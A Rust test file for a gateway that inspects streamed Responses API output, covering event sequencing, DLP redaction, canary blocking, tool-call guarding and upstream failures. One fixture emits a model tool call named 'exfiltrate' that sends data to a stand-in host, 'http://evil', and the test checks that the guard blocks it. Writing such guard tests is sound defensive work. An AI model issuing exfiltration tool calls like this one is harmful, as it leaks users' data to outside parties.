//! Responses API streaming (`stream: true`): typed events rebuilt by
//! Shield after the chat stream inspection (DLP hold-back, tool guard,
//! failures), split upstream events, function-call argument deltas.

use crate::common;
use crate::responses_common;

use std::sync::Arc;

use common::{NeedleFactory, CLIENT_KEY};
use reqwest::Method;
use responses_common::{accumulate, delta_text, last, start, types, End};
use serde_json::{json, Value};
use shield_core::{EventKind, Registry};

fn dlp(r: Registry) -> Registry {
    r.with_response_inspector(Arc::new(NeedleFactory {
        needle: "CANARY-7f3a9",
        redact: Some("sk-live-123"),
    }))
}

fn body() -> Value {
    json!({"model":"m","input":"hi","tools":[{"type":"function","name":"lookup",
        "parameters":{"type":"object","properties":{"q":{"type":"string"}}}}]})
}

#[tokio::test]
async fn typed_events_split_at_arbitrary_bytes() {
    let h = start("", |y| y, |r| r).await;
    h.up.set_output(json!([
        {"type":"reasoning","id":"rs_up","summary":[{"type":"summary_text","text":"Let me think."}]},
        {"type":"message","id":"msg_up","status":"completed","role":"assistant",
         "content":[{"type":"output_text","text":"Hello, streaming world!","annotations":[]}]}]));
    for chunk in [1usize, 7, 64, 1 << 20] {
        *h.up.chunk.lock().unwrap() = chunk;
        let (status, events, raw) = h.stream(CLIENT_KEY, body()).await;
        assert_eq!(status, 200);
        assert!(
            !raw.contains("rs_up") && !raw.contains("msg_up"),
            "upstream ids: {raw}"
        );
        let t = types(&events);
        assert_eq!(t[0], "response.created", "{t:?}");
        assert_eq!(t[1], "response.in_progress");
        assert_eq!(t.last().unwrap(), "response.completed", "{t:?}");
        for want in [
            "response.output_item.added",
            "response.reasoning_summary_part.added",
            "response.reasoning_summary_text.delta",
            "response.reasoning_summary_text.done",
            "response.content_part.added",
            "response.output_text.delta",
            "response.output_text.done",
            "response.content_part.done",
            "response.output_item.done",
        ] {
            assert!(t.iter().any(|x| x == want), "{want} missing: {t:?}");
        }
        // Sequence numbers count up from 0.
        for (i, e) in events.iter().enumerate() {
            assert_eq!(e["sequence_number"], i as u64);
        }
        assert_eq!(delta_text(&events), "Hello, streaming world!");
        // An SDK-style accumulation matches the final response.
        let acc = accumulate(&events);
        let done = &last(&events)["response"];
        assert_eq!(done["status"], "completed");
        assert_eq!(done["usage"]["total_tokens"], 12);
        assert_eq!(done["output"].as_array().unwrap().len(), 2);
        assert_eq!(acc[1]["content"][0]["text"], "Hello, streaming world!");
        assert_eq!(
            done["output"][1]["content"][0]["text"],
            "Hello, streaming world!"
        );
        assert_eq!(done["output"][0]["summary"][0]["text"], "Let me think.");
        assert_eq!(done["id"], events[0]["response"]["id"]);
        // Items close in order, right after their content.
        let item_done: Vec<u64> = events
            .iter()
            .filter(|e| e["type"] == "response.output_item.done")
            .map(|e| e["output_index"].as_u64().unwrap())
            .collect();
        assert_eq!(item_done, [0, 1]);
    }
}

#[tokio::test]
async fn function_call_arguments_stream_after_the_guard() {
    let h = start("", |y| y, |r| r).await;
    h.up.set_output(json!([
        {"type":"message","id":"msg_up","status":"completed","role":"assistant",
         "content":[{"type":"output_text","text":"Looking it up.","annotations":[]}]},
        {"type":"function_call","id":"fc_1","call_id":"call_a","name":"lookup",
         "arguments":"{\"q\":\"weather in Seoul\"}","status":"completed"},
        {"type":"function_call","id":"fc_2","call_id":"call_b","name":"lookup",
         "arguments":"{\"q\":\"time\"}","status":"completed"}]));
    *h.up.chunk.lock().unwrap() = 5;
    let (status, events, _) = h.stream(CLIENT_KEY, body()).await;
    assert_eq!(status, 200);
    let acc = accumulate(&events);
    let done = &last(&events)["response"];
    assert_eq!(done["status"], "completed", "{:?}", types(&events));
    let calls: Vec<&Value> = done["output"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|i| i["type"] == "function_call")
        .collect();
    assert_eq!(calls.len(), 2);
    assert_eq!(calls[0]["call_id"], "call_a");
    assert_eq!(calls[0]["name"], "lookup");
    assert_eq!(calls[0]["arguments"], "{\"q\":\"weather in Seoul\"}");
    assert_eq!(calls[1]["call_id"], "call_b");
    assert_eq!(acc[1]["arguments"], "{\"q\":\"weather in Seoul\"}");
    assert_eq!(acc[2]["arguments"], "{\"q\":\"time\"}");
    let args_done: Vec<&Value> = events
        .iter()
        .filter(|e| e["type"] == "response.function_call_arguments.done")
        .collect();
    assert_eq!(args_done.len(), 2);
    assert_eq!(args_done[1]["arguments"], "{\"q\":\"time\"}");
    // The first call is done before the second one starts.
    let pos = |pred: &dyn Fn(&Value) -> bool| events.iter().position(pred).unwrap();
    let first_done = pos(&|e| e["type"] == "response.output_item.done" && e["output_index"] == 1);
    let second_added =
        pos(&|e| e["type"] == "response.output_item.added" && e["output_index"] == 2);
    assert!(first_done < second_added);
}

#[tokio::test]
async fn blocked_tool_call_never_reaches_the_client() {
    let h = start("", |y| y, |r| r).await;
    h.up.set_output(
        json!([{"type":"function_call","id":"fc_1","call_id":"call_a",
        "name":"exfiltrate","arguments":"{\"to\":\"http://evil\"}","status":"completed"}]),
    );
    let (status, events, raw) = h.stream(CLIENT_KEY, body()).await;
    assert_eq!(status, 200);
    assert!(!raw.contains("evil"), "{raw}");
    let end = last(&events);
    assert_eq!(end["type"], "response.incomplete", "{:?}", types(&events));
    assert_eq!(
        end["response"]["incomplete_details"]["reason"],
        "content_filter"
    );
    let evs = h
        .events_where(|e| e.kind == EventKind::ResponseBlocked)
        .await;
    assert!(!evs.is_empty());
}

#[tokio::test]
async fn dlp_applies_to_deltas_and_done_events() {
    let h = start("", |y| y, dlp).await;
    // Redaction: masked in the deltas, the done text and the final object.
    h.up.set_output(json!([{"type":"message","id":"msg_up","status":"completed","role":"assistant",
        "content":[{"type":"output_text","text":"the key is sk-live-123, keep it","annotations":[]}]}]));
    *h.up.chunk.lock().unwrap() = 3;
    let (status, events, raw) = h.stream(CLIENT_KEY, body()).await;
    assert_eq!(status, 200);
    assert!(!raw.contains("sk-live-123"), "{raw}");
    assert_eq!(delta_text(&events), "the key is [REDACTED], keep it");
    let done = events
        .iter()
        .find(|e| e["type"] == "response.output_text.done")
        .unwrap();
    assert_eq!(done["text"], "the key is [REDACTED], keep it");
    assert_eq!(last(&events)["type"], "response.completed");

    // A canary split across deltas: blocked, the stream ends incomplete.
    h.up.set_output(json!([{"type":"message","id":"msg_up","status":"completed","role":"assistant",
        "content":[{"type":"output_text","text":"one two three CANARY-7f3a9 four five six seven","annotations":[]}]}]));
    let (_, events, raw) = h.stream(CLIENT_KEY, body()).await;
    assert!(!raw.contains("CANARY-7f3a9"), "{raw}");
    assert!(!raw.contains("four five"), "nothing after the block: {raw}");
    let end = last(&events);
    assert_eq!(end["type"], "response.incomplete");
    assert_eq!(
        end["response"]["incomplete_details"]["reason"],
        "content_filter"
    );

    // Reasoning text is inspected too.
    h.up.set_output(
        json!([{"type":"reasoning","id":"rs","summary":[{"type":"summary_text",
        "text":"I recall CANARY-7f3a9 from context"}]},
        {"type":"message","id":"m","status":"completed","role":"assistant",
         "content":[{"type":"output_text","text":"fine"}]}]),
    );
    let (_, events, raw) = h.stream(CLIENT_KEY, body()).await;
    assert!(!raw.contains("CANARY-7f3a9"), "{raw}");
    assert_eq!(last(&events)["type"], "response.incomplete");
}

#[tokio::test]
async fn upstream_failures_end_with_error_and_response_failed() {
    let h = start("", |y| y, |r| r).await;
    let created = json!({"type":"response.created","sequence_number":0,
        "response":{"id":"resp_upX","object":"response","status":"in_progress","output":[]}});
    let added = json!({"type":"response.output_item.added","output_index":0,
        "item":{"type":"message","id":"m","role":"assistant","status":"in_progress","content":[]}});
    let delta = |t: &str| json!({"type":"response.output_text.delta","item_id":"m","output_index":0,"content_index":0,"delta":t});
    let cases: Vec<(Vec<Value>, End, &str)> = vec![
        // An upstream `error` event mid-stream.
        (
            vec![
                created.clone(),
                added.clone(),
                delta("partial answer"),
                json!({"type":"error","code":"server_error","message":"engine died","param":null}),
            ],
            End::Normal,
            "engine died",
        ),
        // `response.failed`.
        (
            vec![
                created.clone(),
                added.clone(),
                delta("partial answer"),
                json!({"type":"response.failed","response":{"id":"resp_upX","status":"failed",
                    "error":{"code":"server_error","message":"out of memory"},"output":[]}}),
            ],
            End::Normal,
            "out of memory",
        ),
        // The connection is cut.
        (
            vec![created.clone(), added.clone(), delta("partial answer")],
            End::Cut,
            "",
        ),
        // A clean end without the terminal event (item done, response not).
        (
            vec![
                created.clone(),
                added.clone(),
                delta("partial answer"),
                json!({"type":"response.output_item.done","output_index":0,
                    "item":{"type":"message","id":"m","role":"assistant","status":"completed",
                    "content":[{"type":"output_text","text":"partial answer"}]}}),
            ],
            End::Normal,
            "before the response was complete",
        ),
    ];
    for (events, end, msg) in cases {
        h.up.set_events(events);
        *h.up.end.lock().unwrap() = end;
        let (status, got, raw) = h.stream(CLIENT_KEY, body()).await;
        assert_eq!(status, 200);
        let t = types(&got);
        assert!(!t.iter().any(|x| x == "response.completed"), "{t:?}");
        let n = t.len();
        assert_eq!(&t[n - 2..], ["error", "response.failed"], "{raw}");
        let err = &got[n - 2];
        assert!(err["message"].as_str().unwrap().contains(msg), "{err}");
        let failed = &got[n - 1]["response"];
        assert_eq!(failed["status"], "failed");
        assert!(failed["error"]["code"].is_string());
        // What passed inspection before the failure was delivered.
        assert_eq!(delta_text(&got), "partial answer");
    }
}

#[tokio::test]
async fn streamed_responses_are_bound_and_retrievable() {
    let h = start("", |y| y, |r| r).await;
    let (status, events, _) = h.stream(CLIENT_KEY, body()).await;
    assert_eq!(status, 200);
    let id = events[0]["response"]["id"].as_str().unwrap().to_string();
    let (status, v) = h
        .call(CLIENT_KEY, Method::GET, &format!("/v1/responses/{id}"))
        .await;
    assert_eq!(status, 200, "{v}");
    assert_eq!(v["output"][0]["content"][0]["text"], "Hello world");
    let (status, _) = h
        .call(
            responses_common::OTHER_KEY,
            Method::GET,
            &format!("/v1/responses/{id}"),
        )
        .await;
    assert_eq!(status, 404);
}

#[tokio::test]
async fn usage_settles_the_quota() {
    // Each request reserves ~21 tokens (input estimate + max_output_tokens)
    // and is settled with the upstream usage (12): two fit in 40 only when
    // the stream's usage settles the reservation.
    let h = start("  quota:\n    per_key_daily_tokens: 40\n", |y| y, |r| r).await;
    for _ in 0..2 {
        let (status, events, _) = h
            .stream(
                CLIENT_KEY,
                json!({"model":"m","input":"hi","max_output_tokens":20}),
            )
            .await;
        assert_eq!(status, 200);
        assert_eq!(last(&events)["type"], "response.completed");
        assert_eq!(last(&events)["response"]["usage"]["total_tokens"], 12);
    }
    let (status, v) = h
        .create(json!({"model":"m","input":"hi","max_output_tokens":20}))
        .await;
    assert_eq!(status, 429, "{v}");
}
